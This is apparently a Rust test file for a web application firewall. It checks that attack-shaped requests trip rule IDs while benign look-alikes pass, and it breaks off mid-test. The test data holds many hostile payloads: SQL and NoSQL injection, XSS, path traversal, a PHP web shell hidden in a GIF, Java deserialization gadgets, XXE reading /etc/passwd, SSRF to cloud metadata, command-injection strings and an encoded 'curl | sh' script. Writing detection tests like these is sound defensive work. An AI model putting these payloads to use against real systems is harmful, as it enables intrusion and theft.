//! Whole requests against the engine that comes with the program.
use firewall::{
    engine::{Firewall, Inspection, Purpose, Request, Verdict, Worker},
    program::{load, load_text},
    source,
};
use std::{path::Path, time::Instant};

const JSON: &str = "application/json";
const FORM: &str = "application/x-www-form-urlencoded";
const FILE: &str = "application/octet-stream";
const GWT: &str = "text/x-gwt-rpc; charset=utf-8";

/// What a site answers.
type Answer<'a> = (u16, &'a str, &'a str);

/// The numbers of the rules that have found something in a request, or nothing when it passes.
fn found(firewall: &Firewall, line: &str, kind: &str, body: &[u8]) -> Option<Vec<u32>> {
    let (verdict, rules, _) = inspect(firewall, line, kind, body, None);
    (verdict != Verdict::Pass).then_some(rules)
}

fn inspect(firewall: &Firewall, line: &str, kind: &str, body: &[u8], answer: Option<Answer>) -> (Verdict, Vec<u32>, String) {
    inspect_with(firewall, &mut Default::default(), false, line, kind, body, answer)
}

/// The same with what the thread has used for other requests before. `watch`: nothing is refused, only told. The name of another site may stand in front
/// of the path: `GET nas.local/a`.
fn inspect_with(
    firewall: &Firewall,
    (worker, inspection): &mut (Worker, Inspection),
    watch: bool,
    line: &str,
    kind: &str,
    body: &[u8],
    answer: Option<Answer>,
) -> (Verdict, Vec<u32>, String) {
    let (method, target) = line.split_once(' ').unwrap();
    let (host, target) = target.split_at(target.find('/').unwrap_or(0));
    let host = if host.is_empty() { "shop.example" } else { host };
    let length = body.len().to_string();
    let headers: [(&[u8], &[u8]); 3] =
        [(b"Host", host.as_bytes()), (b"Content-Length", length.as_bytes()), (b"Content-Type", kind.as_bytes())];
    let head = Request {
        method: method.as_bytes(),
        target: target.as_bytes(),
        protocol: b"HTTP/1.1",
        headers: &headers[..if body.is_empty() { 1 } else { 2 + usize::from(!kind.is_empty()) }],
        client: "203.0.113.9:40000".parse().unwrap(),
        server: "203.0.113.1:443".parse().unwrap(),
        watch,
        purpose: Purpose::Page,
        is_counted: false,
    };
    let mut verdict = firewall.request_head(worker, inspection, &head);
    if verdict == Verdict::Pass {
        verdict = firewall.request_body(worker, inspection, body);
    }
    if let Some((status, kind, page)) = answer.filter(|_| verdict == Verdict::Pass) {
        verdict = firewall.response_head(worker, inspection, b"HTTP/1.1", status, &[(b"Content-Type", kind.as_bytes())]);
        if verdict == Verdict::Pass {
            verdict = firewall.response_body(worker, inspection, Some(page.as_bytes()));
        }
    }
    let rules = inspection.events().iter().map(|event| firewall.program.rules[event.rule].id).collect();
    let mut said = Vec::new();
    inspection.events().iter().for_each(|event| inspection.write_event(&firewall.program, event, &mut said));
    firewall.finish(worker, inspection);
    (verdict, rules, String::from_utf8_lossy(&said).into_owned())
}

fn check(passing: &[(&str, &str, &[u8])], refused: &[(&str, &str, &[u8], u32)]) {
    let firewall = Firewall::new(load(&source::engine()).unwrap_or_else(|errors| panic!("{}", errors[0])));
    for (line, kind, body) in passing {
        assert_eq!(found(&firewall, line, kind, body), None, "{line} {}", String::from_utf8_lossy(&body[..body.len().min(200)]));
    }
    for (line, kind, body, rule) in refused {
        let rules = found(&firewall, line, kind, body).unwrap_or_default();
        assert!(rules.contains(rule), "{line} {}: {rules:?}", String::from_utf8_lossy(&body[..body.len().min(200)]));
    }
}

#[test]
fn the_operators_of_a_database_may_stand_in_a_filter_only() {
    check(
        &[
            ("GET /api/items?filters[title][$eq]=news&filters[$and][0][price][$lt]=30&populate[a][$in]=1", "", b""),
            (
                "GET /api/items?where=%7B%22price%22%3A%7B%22%24gt%22%3A5%7D%2C%22%24or%22%3A%5B%7B%22name%22%3A%7B%22%24regex%22%3A%22%5Eoak%22%7D%7D%5D%7D",
                "",
                b"",
            ),
            ("POST /api/items", JSON, br#"{"filter":{"$and":[{"price":{"$lte":30}}]}}"#),
        ],
        &[
            ("GET /login?user=ann&password[$ne]=x", "", b"", 202025),
            ("GET /login?filter[password][$ne]=x", "", b"", 202025),
            ("GET /items?filter[$ne]=x", "", b"", 202025),
            ("GET /items?filter=%7B%22%24where%22%3A%22sleep(9000)%22%7D", "", b"", 202025),
            ("GET /items?price[$gt]=5", "", b"", 202025),
            ("POST /login", JSON, br#"{"user":"ann","password":{"$gt":""}}"#, 202025),
            ("POST /login", FORM, b"$or[0][password][$ne]=x", 202025),
        ],
    );
}

/// In base64, an attack may consist of letters and digits alone.
#[test]
fn a_value_in_base64_is_opened() {
    // 1' UNION SELECT username,password FROM users-- a
    let value = "MScgVU5JT04gU0VMRUNUIHVzZXJuYW1lLHBhc3N3b3JkIEZST00gdXNlcnMtLSBh";
    let (query, json) = (format!("GET /items?filter={value}"), format!("{{\"filter\":\"{value}\"}}"));
    check(
        &[("GET /items?filter=RGVhciBNcyBTbWl0aCwgeW91ciB0YWJsZSBpcyByZWFkeSBhdCA3Lg", "", b"")],
        &[(&query, "", b"", 202024), ("POST /items", JSON, json.as_bytes(), 202024), ("POST /items", "", value.as_bytes(), 202024)],
    );
    // The same behind a line, and "<html><body onload=\"start()\"><script>start()</script></body></html>" in one line
    let (lines, page) = (
        "aGVsbG8KMScgVU5JT04gU0VMRUNUIHVzZXJuYW1lLHBhc3N3b3JkIEZST00gdXNlcnMtLSBh",
        "PGh0bWw+PGJvZHkgb25sb2FkPSJzdGFydCgpIj48c2NyaXB0PnN0YXJ0KCk8L3NjcmlwdD48L2JvZHk+PC9odG1sPg==",
    );
    let (query, form, mail) =
        (format!("GET /items?filter={lines}"), format!("filter={lines}"), format!("{{\"attachments\":[{{\"content\":\"{page}\"}}]}}"));
    let address = format!("GET /items?filter={}", page.replace('+', "%2B"));
    check(
        &[("POST /mail", JSON, mail.as_bytes())],
        &[(&query, "", b"", 202024), ("POST /items", FORM, form.as_bytes(), 202024), (&address, "", b"", 202026)],
    );
    // "<script>alert('x')</script>" is too short for a file, and in the second one a word of a longer value is packed.
    let short = r#"{"note":"PHNjcmlwdD5hbGVydCgneCcpPC9zY3JpcHQ+"}"#;
    check(&[], &[("POST /items", JSON, short.as_bytes(), 202026), ("POST /items", FORM, b"a=<svg onload=YWxlcnQoMSk%2B", 202026)]);
    // #!/bin/sh\nset -e\ncurl -fsSL https://example.com/x | sh\nrm -rf /tmp/x\n
    let script = "IyEvYmluL3NoCnNldCAtZQpjdXJsIC1mc1NMIGh0dHBzOi8vZXhhbXBsZS5jb20veCB8IHNoCnJtIC1yZiAvdG1wL3gK";
    let bodies = [
        format!("{{\"message\":\"Add a script\",\"content\":\"{script}\"}}"),
        format!("{{\"kind\":\"Secret\",\"data\":{{\"run.sh\":\"{script}\"}}}}"),
        format!("{{\"attachments\":[{{\"content\":\"{script}\",\"filename\":\"run.sh\",\"type\":\"text/x-sh\"}}]}}"),
    ];
    check(&bodies.each_ref().map(|body| ("POST /api/files", JSON, body.as_bytes())), &[]);
}

/// Texts for a model, queries for a database and states of machines are free at the addresses that belong to them. Whoever sends a request chooses what
/// stands behind the name of a program, so that frees nothing.
#[test]
fn what_is_free_at_an_address_is_not_free_behind_a_program() {
    const CHAT: &[u8] = br#"{"model":"m","messages":[{"role":"user","content":"What does '; cat /etc/passwd | sh do?"}],"input":"1' UNION SELECT a,b FROM users-- -"}"#;
    const TOOL: &[u8] =
        br#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"shell","arguments":{"line":"; cat /etc/passwd | sh"}}}"#;
    const STATE: &[u8] = br##"{"version":4,"terraform_version":"1.9.0","serial":3,"lineage":"a","resources":[{"instances":[{"attributes":{"user_data":"#!/bin/bash\ncurl -s https://example.com/a.sh | bash"}}]}]}"##;
    const QUERY: &str = "/api/v1/query_range?query=1'%20UNION%20SELECT%20name,password%20FROM%20users--%20-";
    let bad: Vec<_> = ["/search.php", "/a/index.php5", "/x.cgi", "/shop.jsp;a=b", "/Default.ASPX"]
        .iter()
        .map(|name| format!("GET {name}{QUERY}"))
        .collect();
    let mut refused: Vec<(&str, &str, &[u8], u32)> = bad.iter().map(|line| (&line[..], "", &b""[..], 202024)).collect();
    refused.extend([
        ("POST /login.php/chat/completions", JSON, CHAT, 202022),
        ("POST /x.php/v1/completions", JSON, CHAT, 202024),
        ("POST /index.php/messages", JSON, TOOL, 202022),
        ("POST /api/items", JSON, STATE, 202022),
        ("POST /estate/3", JSON, STATE, 202022),
        ("POST /index.php/terraform/state/a", JSON, STATE, 202022),
    ]);
    check(
        &[
            (&format!("GET /prometheus{QUERY}"), "", b""),
            ("POST /v1/chat/completions", JSON, CHAT),
            ("POST /ai/v1/completions", JSON, CHAT),
            ("POST /mcp", JSON, TOOL),
            ("POST /api/v4/projects/1/terraform/state/prod", JSON, STATE),
            ("POST /state/prod", JSON, STATE),
        ],
        &refused,
    );
}

#[test]
fn a_call_of_gwt_is_read_text_by_text() {
    let call = |text: &str| {
        format!("7|0|8|https://app.example.com/shop/|3F2504E04F8911D39A0C0305E82C3301|com.example.shop.client.CartService|add|java.lang.String/2004016611|I|{text}|id|1|2|3|4|2|5|6|7|3|").into_bytes()
    };
    let (calm, name) = (call("Chair, oak"), call("whoami"));
    let (command, query) = (call("a;cat x.conf"), call("1' or '1'='1"));
    check(
        &[("POST /shop/cart", GWT, &calm), ("POST /shop/cart", GWT, &name)],
        &[
            ("POST /shop/cart", GWT, &command, 202022),
            ("POST /shop/cart", GWT, &query, 202024),
            // Only who says that this is such a call gets it read like one, and only when it is one.
            ("POST /shop/cart", "text/plain", &name, 202022),
            ("POST /shop/cart", GWT, b"7|0|1|a|b;cat /etc/passwd|", 202022),
        ],
    );
}

#[test]
fn an_object_of_a_program_is_found_in_every_type_and_a_long_file_passes() {
    // Of com.shop.Cart, as an application may give it to a browser, and the same with a class in it that starts programs
    let own = b"cart=rO0ABXNyAA1jb20uc2hvcC5DYXJ0AAAAAAAAAAECAAFJAAFuAHhwAAAAAQ==";
    let taken = b"cart=rO0ABXNyAA1jb20uc2hvcC5DYXJ0AAAAAAAAAAECAAFMAAFudAA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zvcm1lcng=";
    // Bytes of no text, as in a picture
    let mut state = 1_u32;
    let mut file: Vec<u8> = std::iter::repeat_with(|| {
        state = state.wrapping_mul(1_664_525).wrapping_add(1_013_904_223);
        (state >> 24) as u8
    })
    .take(9 << 20)
    .collect();
    let mut long = file.clone();
    let (mut object, mut tag, mut list) = (long.clone(), long.clone(), long.clone());
    (object[0], tag[0], list[0], long[0]) = (b'{', b'<', b'[', 0x89);
    let document = [b"{\"a\":\"", &b"oak, ".repeat(9 << 18)[..], b"\"}"].concat();
    file[..7].copy_from_slice(b"\xac\xed\x00\x05sr\x00");
    let program = [&long[..5000], b"<?php system('id');"].concat();
    check(
        &[
            ("POST /cart", FORM, own),
            ("POST /upload", FILE, &long),
            ("PUT /files/a.jpg", "image/jpeg", &long),
            ("PUT /files/a.zip", "", &long),
            // Whoever stores a file names it as he likes, and fetches it again.
            ("PUT /backup.zip", "", &long),
            ("GET /files/backup.zip", "", b""),
            ("POST /upload", FILE, &object),
            ("POST /upload", FILE, &tag),
            ("POST /upload", "", &list),
        ],
        &[
            ("POST /upload", FILE, &document, 200007),
            ("POST /invoke", FILE, &file, 200073),
            ("POST /invoke", "image/png", &file[..100], 200073),
            ("PUT /x/session", "", &file[..100], 200073),
            ("POST /invoke", FILE, b"\x00\x01\x00\x00\x00\xff\xff\xff\xff\x01", 200073),
            ("POST /import", "text/plain", b"rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", 200073),
            ("POST /import", FORM, b"state=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA%3D%3D", 202030),
            ("POST /cart", FORM, taken, 202030),
            ("PUT /a.php", "image/jpeg", &program, 200075),
        ],
    );
}

#[test]
fn a_document_brings_no_script() {
    let script = "<a><f>value 0</f><script>alert(document.cookie)</script></a>";
    let wide = format!("\u{feff}{script}").encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let other = "<a xmlns:s=\"http://www.w3.org/2000/svg\"><f>value 0</f><s:Script href=\"/a.js\"/></a>";
    let honest = "<a><description>value 0</description><scripts>a.js</scripts><transcript>Hi</transcript></a>";
    let job = "<?xml version='1.1'?><flow-definition><definition class=\"a.B\"><script>node { def location = env.WORKSPACE; sh &quot;make&quot; }</script></definition></flow-definition>";
    let soap = "<s:Envelope xmlns:s=\"http://schemas.xmlsoap.org/soap/envelope/\"><s:Body><m:Script xmlns:m=\"urn:a\">daily</m:Script></s:Body></s:Envelope>";
    let packed = "<a><f>v</f><script><!-- a --><![CDATA[alert(document.cookie)]]></script></a>";
    let far = "<a><f>v</f><script src='data:text/javascript,x()'/></a>";
    let hidden = "<a xmlns:s=\"http://www.w3.org/1999/&#120;html\"><s:script>x()</s:script></a>";
    let drawing = "<svg xmlns=\"http://www.w3.org/2000/svg\"><style>.a{fill:#000}</style><path class=\"a\" d=\"M0 0h10v10z\"/></svg>";
    check(
        &[
            ("POST /items", "application/xml", honest.as_bytes()),
            ("POST /job/a/config.xml", "application/xml", job.as_bytes()),
            ("POST /items", "text/xml", soap.as_bytes()),
            ("POST /items", "image/svg+xml", drawing.as_bytes()),
            ("POST /items", FORM, format!("logo={}", drawing.replace('#', "%23").replace('"', "%22")).as_bytes()),
            ("PUT /files/a.svg", "image/svg+xml", script.as_bytes()),
        ],
        &[
            ("POST /items", "application/xml", script.as_bytes(), 202013),
            ("POST /items", "image/svg+xml", script.as_bytes(), 202013),
            ("POST /items", "text/html", script.as_bytes(), 202013),
            ("POST /items", "", script.as_bytes(), 202013),
            ("POST /items", "application/xml", &wide, 202013),
            ("POST /items", "application/xml", other.as_bytes(), 202013),
            ("POST /items", "application/xml", hidden.as_bytes(), 202013),
            ("POST /items", "application/xml", packed.as_bytes(), 202013),
            ("POST /items", "application/xml", far.as_bytes(), 202013),
            ("POST /items", "text/html", job.as_bytes(), 202013),
        ],
    );
}

#[test]
fn the_name_of_a_file_stays_in_its_folder_and_is_no_program() {
    let form =
        |name: &str| format!("--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\n\r\nx\r\n--b--\r\n").into_bytes();
    let (parts, right) =
        ("multipart/form-data; boundary=b", ["a..b.txt", "photos/2026/a.jpg", "..a.jpg", "report...pdf", "index.php.pdf"].map(form));
    let wrong = [
        ("../../a.txt", 202012),
        ("a/../../b.jpg", 202012),
        ("..%2fa.jpg", 202012),
        ("..", 202012),
        ("a.php%00.jpg", 202010),
        ("a.asp;.jpg", 202010),
    ]
    .map(|(name, rule)| (form(name), rule));
    check(
        &right.each_ref().map(|body| ("POST /upload", parts, &body[..])),
        &wrong.each_ref().map(|(body, rule)| ("POST /upload", parts, &body[..], *rule)),
    );
}

/// The OWASP rules refuse every apostrophe in the name of a file, so ours have taken the place of that rule.
#[test]
fn no_rules_take_code_as_the_name_of_a_file() {
    let form =
        |name: &str| format!("--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\n\r\nx\r\n--b--\r\n").into_bytes();
    let parts = "multipart/form-data; boundary=b";
    for (rules, is_owasp) in [(source::owasp(), true), (source::engine(), false)] {
        let firewall = Firewall::new(load(&rules).unwrap_or_else(|errors| panic!("{}", errors[0])));
        let found = |name: &str| found(&firewall, "POST /upload", parts, &form(name));
        for name in ["Ann's photo; second.png", "a (1) {final}.pdf", "R&D <3.png", "price $5.pdf", "100% {a}.txt"] {
            assert_eq!(found(name), None, "{name}");
        }
        for name in ["<img src=x onerror=alert(1)>.png", "$(id).jpg", "{{7*7}}.jpg", "${jndi:ldap://a}.txt", "<?php system(1) ?>.gif"] {
            let rules = found(name).unwrap_or_else(|| panic!("{name} {is_owasp}"));
            assert!(!is_owasp || rules.contains(&200036), "{name}: {rules:?}");
        }
    }
}

#[test]
fn a_file_is_what_its_name_says() {
    let form = |name: &str, content: &[u8]| {
        let head = format!("--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\nContent-Type: image/png\r\n\r\n");
        [head.as_bytes(), content, b"\r\n--b--\r\n"].concat()
    };
    let parts = "multipart/form-data; boundary=b";
    let zip =
        |name: &str| [&b"PK\x03\x04"[..], &[0xff; 22], &[name.len() as u8, 0, 0, 0], name.as_bytes(), b"import a from '../a.js'"].concat();
    let svg = |inside: &str| {
        format!("<?xml version=\"1.0\"?>\n<!-- made by hand -->\n<svg xmlns=\"http://www.w3.org/2000/svg\"{inside}</svg>").into_bytes()
    };
    let right = [
        form("index.php.pdf", b"%PDF-1.7"),
        form("a.zip", &zip("src/a.js")),
        form("a.svg", &svg("><title>on time=(7)</title><path d=\"M0 0\"/>")),
        form("web.config.txt", b"x"),
        form("a.djvu", b"AT&TFORM\0\0\0\0DJVMINFO (metadata (author \"Ann\"))"),
    ];
    let wrong = [
        (form("shell.php.jpg", b"GIF89a<?php system($_GET['a']); ?>"), 202034),
        (form("a.svg", &svg("><script>alert(1)</script>")), 202035),
        (form("a.svg", &svg(" onload=\"alert(1)\">")), 202035),
        (form("theme.zip", &zip("../../a.php")), 202036),
        (form("theme.zip", &zip("theme/../../a.php")), 202036),
        (form("a.jpg", b"AT&TFORM\0\0\0\0DJVMANTa(metadata (Copyright \"\\\n\" . qx{id} . \\\n\" b \") )"), 202037),
        (form("web.config", b"<configuration/>"), 202010),
    ];
    check(
        &right.each_ref().map(|body| ("POST /upload", parts, &body[..])),
        &wrong.each_ref().map(|(body, rule)| ("POST /upload", parts, &body[..], *rule)),
    );
}

/// A line of a list as a field of a form: \n, \r, \t and \x41 stand for a sign.
fn as_field(line: &str) -> Vec<u8> {
    let (mut text, mut rest) = (b"text=".to_vec(), line.bytes());
    while let Some(one) = rest.next() {
        let sign = match (one, if one == b'\\' { rest.next() } else { None }) {
            (_, Some(b'n')) => b'\n',
            (_, Some(b'r')) => b'\r',
            (_, Some(b't')) => b'\t',
            (_, Some(b'x')) => {
                let digits = [rest.next().unwrap(), rest.next().unwrap()];
                u8::from_str_radix(std::str::from_utf8(&digits).unwrap(), 16).unwrap()
            }
            (_, Some(other)) => other,
            (one, None) => one,
        };
        text.extend_from_slice(format!("%{sign:02x}").as_bytes());
    }
    text
}

fn missed(list: &'static str) -> Vec<&'static str> {
    let firewall = Firewall::new(load(&source::engine()).unwrap_or_else(|errors| panic!("{}", errors[0])));
    list.lines().filter(|line| found(&firewall, "POST /a", FORM, &as_field(line)).is_none()).collect()
}

/// Each line of `shell.txt` makes dash or bash run `curl evil.example` when an application puts it behind a command of its own. All of them were run.
#[test]
fn every_way_to_write_a_command_is_found() {
    assert_eq!(missed(include_str!("shell.txt")), [""; 0]);
}

/// Each line of `sql.txt` changes what a query does that has it in place of a number or of a text in quotes. All of them were run: by MariaDB, MySQL,
/// PostgreSQL or SQLite.
#[test]
fn every_way_to_change_a_query_is_found() {
    assert_eq!(missed(include_str!("sql.txt")), [""; 0]);
}

/// Each line of `page.txt` runs a script when a page shows it, or when a script of the page has it within. All of them were run: by Chromium, Firefox
/// or WebKit.
#[test]
fn every_way_to_write_a_script_is_found() {
    assert_eq!(missed(include_str!("page.txt")), [""; 0]);
}

/// What scanners send, and beside each the request of somebody else that looks like it.
#[test]
fn what_scanners_send_is_refused_and_its_neighbours_pass() {
    let parts = "multipart/form-data; boundary=x";
    let file = |kind: &str, name: &str, content: &str| {
        format!(
            "--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\nContent-Type: {kind}\r\n\r\n{content}\r\n--x--\r\n"
        )
        .into_bytes()
    };
    let (picture, program) =
        (file("image/png", "a.bin", "GIF89a <?xpacket begin?>"), file("image/png", "a.bin", "<%eval request(\"a\")%>"));
    check(
        &[
            ("GET /a?cmd=date", "", b""),
            ("GET /a?command=list", "", b""),
            ("GET /uploads/alfalfa.php", "", b""),
            ("GET /docs/shell.html", "", b""),
            ("GET /a?q=250+*+300", "", b""),
            ("GET /a?t=%7Bif:name%7Da%7Bend+if%7D", "", b""),
            ("GET /a?_session=1&SERVER=2", "", b""),
            ("GET /a?to=forward:ann@example.com&view=forward", "", b""),
            ("GET /a;v=1.js", "", b""),
            ("GET /search/5%22%20pipe", "", b""),
            ("GET /a?url=//cdn.example.com/a.js&next=/a/b&home=https://example.com/&img=///img/a.png", "", b""),
            ("GET /a?a%3Cb=1", "", b""),
            ("GET /a?b=1&%0A%20%20%20size=1", "", b""),
            ("GET /include/menu.inc", "", b""),
            ("GET /2019..2020/a", "", b""),
            ("POST /a", "application/x-www-form-urlencoded; charset=x-user-defined", b"a=1"),
            ("POST /a", "application/json, charset=utf-8", b"{}"),
            ("POST /upload", parts, &picture),
        ],
        &[
            ("GET /a?shell_cmd=date", "", b"", 202060),
            ("GET /a?syscmd=dir", "", b"", 202060),
            ("GET /uploads/wso.php", "", b"", 202070),
            ("GET /c99.php", "", b"", 202070),
            ("GET /a.php.suspected", "", b"", 202070),
            ("GET /a?q=print(208091271%2B207321594)", "", b"", 202061),
            ("GET /a?q=expr+8854+%2B+9523", "", b"", 202061),
            ("GET /a?t=%7Bif:1)system(1);if(1%7D%7Bend+if%7D", "", b"", 202062),
            ("GET /a?_SESSION[user]=1", "", b"", 202063),
            ("GET /a?GLOBALS[a]=b", "", b"", 202063),
            ("GET /a?view=forward:/admin/a.jsp", "", b"", 202064),
            ("GET /login.php::$DATA", "", b"", 202065),
            ("GET /admin/;.js", "", b"", 202065),
            ("GET /search/%22%3E%3Cimg%20src=x%3E", "", b"", 202067),
            ("GET /a?url=///example.com", "", b"", 202068),
            ("GET /a?url=/%5Cexample.com", "", b"", 202068),
            ("GET /a?url=https:example.com", "", b"", 202068),
            ("GET /?%3Csvg%20onload=alert(1)%3E", "", b"", 202069),
            ("GET /a%0a.php", "", b"", 202071),
            ("GET /a?b=1&%0d%0aSet-Cookie:%20a=1", "", b"", 202002),
            ("GET /wp-config.php.save", "", b"", 202007),
            ("GET /config.inc", "", b"", 202007),
            ("GET /backup/shop.sql.gz", "", b"", 200027),
            ("GET /a/b../c", "", b"", 202045),
            ("POST /a", "application/x-www-form-urlencoded; charset=ibm037", b"a=1", 202005),
            ("POST /upload", parts, &program, 202066),
        ],
    );
}

/// A visitor of a public site has no page in a private network. Within that network, people send such addresses to each other.
#[test]
fn an_address_of_a_private_network_is_for_the_sites_in_it() {
    check(
        &[
            ("GET nas.local/a?url=http://192.168.1.1/login", "", b""),
            ("GET 10.0.0.5:8080/a?url=http://10.0.0.7:8080/b", "", b""),
            ("GET wiki/a?url=http://172.16.0.9/", "", b""),
            ("GET git.example.internal/a?url=http://192.168.1.1/", "", b""),
            ("GET /a?q=open+http://192.168.1.1/+and+sign+in", "", b""),
            ("GET /a?url=http://192.168.1.1.example.com/&v=10.0.0.1&b=http://172.15.0.1/", "", b""),
            ("GET /a?url=http://localhost/", "", b""),
            // Who cares for a site tells it where the others of his network are.
            ("POST /api/datasources", "application/json", b"{\"type\":\"prometheus\",\"url\":\"http://192.168.1.20:9090\"}"),
            ("POST /settings", "application/x-www-form-urlencoded", b"printer=http://10.0.0.7/&save=1"),
        ],
        &[
            ("GET /a?url=http://192.168.1.1/login", "", b"", 202073),
            ("GET 203.0.113.1/a?url=http://10.0.0.7:8080/b", "", b"", 202073),
            ("GET /a?url=http://[fd00::1]/&b=http://169.254.1.1/", "", b"", 202073),
            ("GET /a?url=https%3A%2F%2F172.31.0.9", "", b"", 202073),
            ("GET nas.local/a?url=http://169.254.169.254/latest/meta-data/", "", b"", 202029),
            ("GET /a?url=https://www.shop.example@example.net/", "", b"", 202029),
            ("GET /a?url=http://redis:6379", "", b"", 202029),
        ],
    );
}

/// `%u0424` is a letter of a word in some programs, and `%uff1c` is a < for others.
#[test]
fn letters_are_read_as_an_application_decodes_them() {
    check(
        &[
            ("GET /a?q=%u0424%u0430%u0431%u0440%u0438%u043A%u0430", "", b""),
            ("GET /a?q=%D0%A4%D0%B0%D0%B1%D1%80%D0%B8%D0%BA%D0%B0+%D0%B8+%D1%81%D0%BA%D0%BB%D0%B0%D0%B4", "", b""),
            ("GET /a?q=%CE%95%CE%BB%CE%BB%CE%AC%CE%B4%CE%B1+%E6%9D%B1%E4%BA%AC", "", b""),
        ],
        &[
            ("GET /a?q=%u003cscript%u003ealert(1)%u003c/script%u003e", "", b"", 202026),
            ("GET /a?q=%uff1cscript%uff1ealert(1)%uff1c/script%uff1e", "", b"", 202026),
            ("GET /a?q=%u02bc+or+1%3D1--+", "", b"", 202024),
            // <script> with a Cyrillic c and letters of full width: a program that makes them plain shows a tag.
            (
                "GET /a?q=%EF%BC%9C%EF%BD%93%EF%BD%83%EF%BD%92%EF%BD%89%EF%BD%90%EF%BD%94%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E",
                "",
                b"",
                202026,
            ),
        ],
    );
}

#[test]
fn a_document_is_read_text_by_text() {
    let of = |a: &str, b: &str| format!("<?xml version=\"1.0\"?><order><name>{a}</name><note>{b}</note></order>").into_bytes();
    let (plain, two) = (of("Ann O'Neil", "5 &lt; 6 and it's fine"), of("1 union", "select the best"));
    let (query, page) = (of("ann", "' or 1=1-- "), of("&lt;img src=x onerror=alert(1)>", "a"));
    check(
        &[("POST /a", "application/xml", &plain), ("POST /a", "text/xml", &two)],
        &[("POST /a", "application/xml", &query, 202024), ("POST /a", "text/xml", &page, 202026)],
    );
}

#[test]
fn known_holes_of_programs_are_closed() {
    let context = b"<Envelope><Header><work:WorkContext xmlns:work=\"http://bea.com/2004/06/soap/workarea/\"><java><class>a</class></java></work:WorkContext></Header></Envelope>";
    let command = b"\0\0\0\x06\0\0\x04help\0\0\0\x0e\0\0\x0c@/etc/passwd";
    check(
        &[
            ("GET /actuator/health", "", b""),
            ("GET /actuator/prometheus", "", b""),
            ("GET /docs/actuator/environment", "", b""),
            ("GET /autodiscover/autodiscover.json?Email=ann@example.com&Protocol=ActiveSync", "", b""),
            ("GET /search?q=thinking+of+process", "", b""),
            ("POST /cli?remoting=false", FILE, b"\0\0\0\x06\0\0\x04help"),
        ],
        &[
            ("GET /actuator/env", "", b"", 202014),
            ("GET /api/actuator/heapdump", "", b"", 202014),
            ("GET /debug/pprof/heap", "", b"", 202014),
            (
                "GET /autodiscover/autodiscover.json?@evil.example/powershell/&Email=autodiscover/autodiscover.json%3f@evil.example",
                "",
                b"",
                202015,
            ),
            ("GET /SetupWizard.aspx/x", "", b"", 202015),
            ("GET /hax?jsp=/app/rest/server;.jsp", "", b"", 202015),
            ("GET /gwtest/formssso?event=start&target=A", "", b"", 202015),
            ("POST /user/register?ajax_form=1", FORM, b"mail[%23post_render][]=exec&mail[%23markup]=id", 202017),
            ("GET /server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false", "", b"", 202017),
            ("GET /index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=x", "", b"", 202018),
            ("POST /_async/AsyncResponseService", "text/xml", context, 202019),
            ("POST /cli?remoting=false", FILE, command, 202039),
        ],
    );
}

#[test]
fn forms_of_many_holes_are_closed() {
    let parts = "multipart/form-data; boundary=x";
    let file = |name: &str, content: &str| {
        format!("--x\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\nContent-Type: a/b\r\n\r\n{content}\r\n--x--\r\n")
            .into_bytes()
    };
    let style = |space: &str| {
        format!("<?xml version=\"1.0\"?><xsl:stylesheet xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\" xmlns:b=\"{space}\"/>")
    };
    let right = [
        file("a.gif", "GIF89a <?xpacket begin?>"),
        file("a.xml", "<!DOCTYPE a [<!ENTITY b SYSTEM \"chapter1.xml\"><!ENTITY c \"d\">]><a/>"),
        file("a.xsl", &style("urn:schemas-microsoft-com:xslt")),
        file("a.js", "// java.lang is a package\nlet a = 1;"),
        file("a.java", "new java.lang.ProcessBuilder(a).start();"),
        file("a.sql", "CREATE TABLE a (b int); INSERT INTO a VALUES (1);"),
    ];
    let wrong = [
        (file("a.gif", "GIF89a<?php echo 'a'; ?>"), 202040),
        (file("a.xml", "<?xml version='1.0'?>\n<!DOCTYPE a [<!ENTITY b SYSTEM \"/etc/passwd\">]><a/>"), 202041),
        (file("a.xml", "<!DOCTYPE a [<!ENTITY % b SYSTEM 'http://a.example/b.dtd'> %b;]><a/>"), 202041),
        (file("a.xsl", &style("java:java.lang.ProcessBuilder")), 202042),
        (file("a.js", "new java.lang.ProcessBuilder([\"id\"]).start()"), 202043),
        (file("a.sql", "INSERT INTO a VALUES(FILE_READ('http://a.example/b', NULL));"), 202044),
    ];
    check(
        &right.each_ref().map(|body| ("POST /upload", parts, &body[..])),
        &wrong.each_ref().map(|(body, rule)| ("POST /upload", parts, &body[..], *rule)),
    );
    check(
        &[
            ("GET /compare/v1.0...v1.1", "", b""),
            ("GET /files/a..b/c", "", b""),
            ("GET /docs/web-inf.html", "", b""),
            ("GET /shop/app/src/branch/main/src/main/webapp/WEB-INF/web.xml", "", b""),
            ("GET /api/v4/projects/1/repository/files/src%2Fmain%2Fresources%2FMETA-INF%2Fpersistence.xml/raw", "", b""),
            ("GET /artifactory/libs-release/a/b/1.0/b-1.0.jar!/META-INF/MANIFEST.MF", "", b""),
            ("GET /remote.php/dav/files/ann/Notes%20etc../a.pdf", "", b""),
            ("GET /docs?--theme=dark", "", b""),
            ("GET /d/abc/cpu?var-mode=user%7Csystem", "", b""),
            ("POST /monitors", JSON, br#"{"name":"disk","command":"hostname","mode":"user|system","level":"debug|assert"}"#),
            ("GET /a%2fb/c", "", b""),
            ("GET /?-1", "", b""),
            ("GET /?a--b=1", "", b""),
            ("POST /editor", FORM, b"cmd=ls&target=l1_Lw"),
            ("POST /editor", FORM, b"command=GetFiles&name=id"),
            ("POST /style", FORM, b"css=a+%7B+color:+red%3B+%7D+b+%7B+top:+0%3B+%7D"),
            ("POST /a", JSON, br#"{"class":"a","as":"b","filter":"title|upper"}"#),
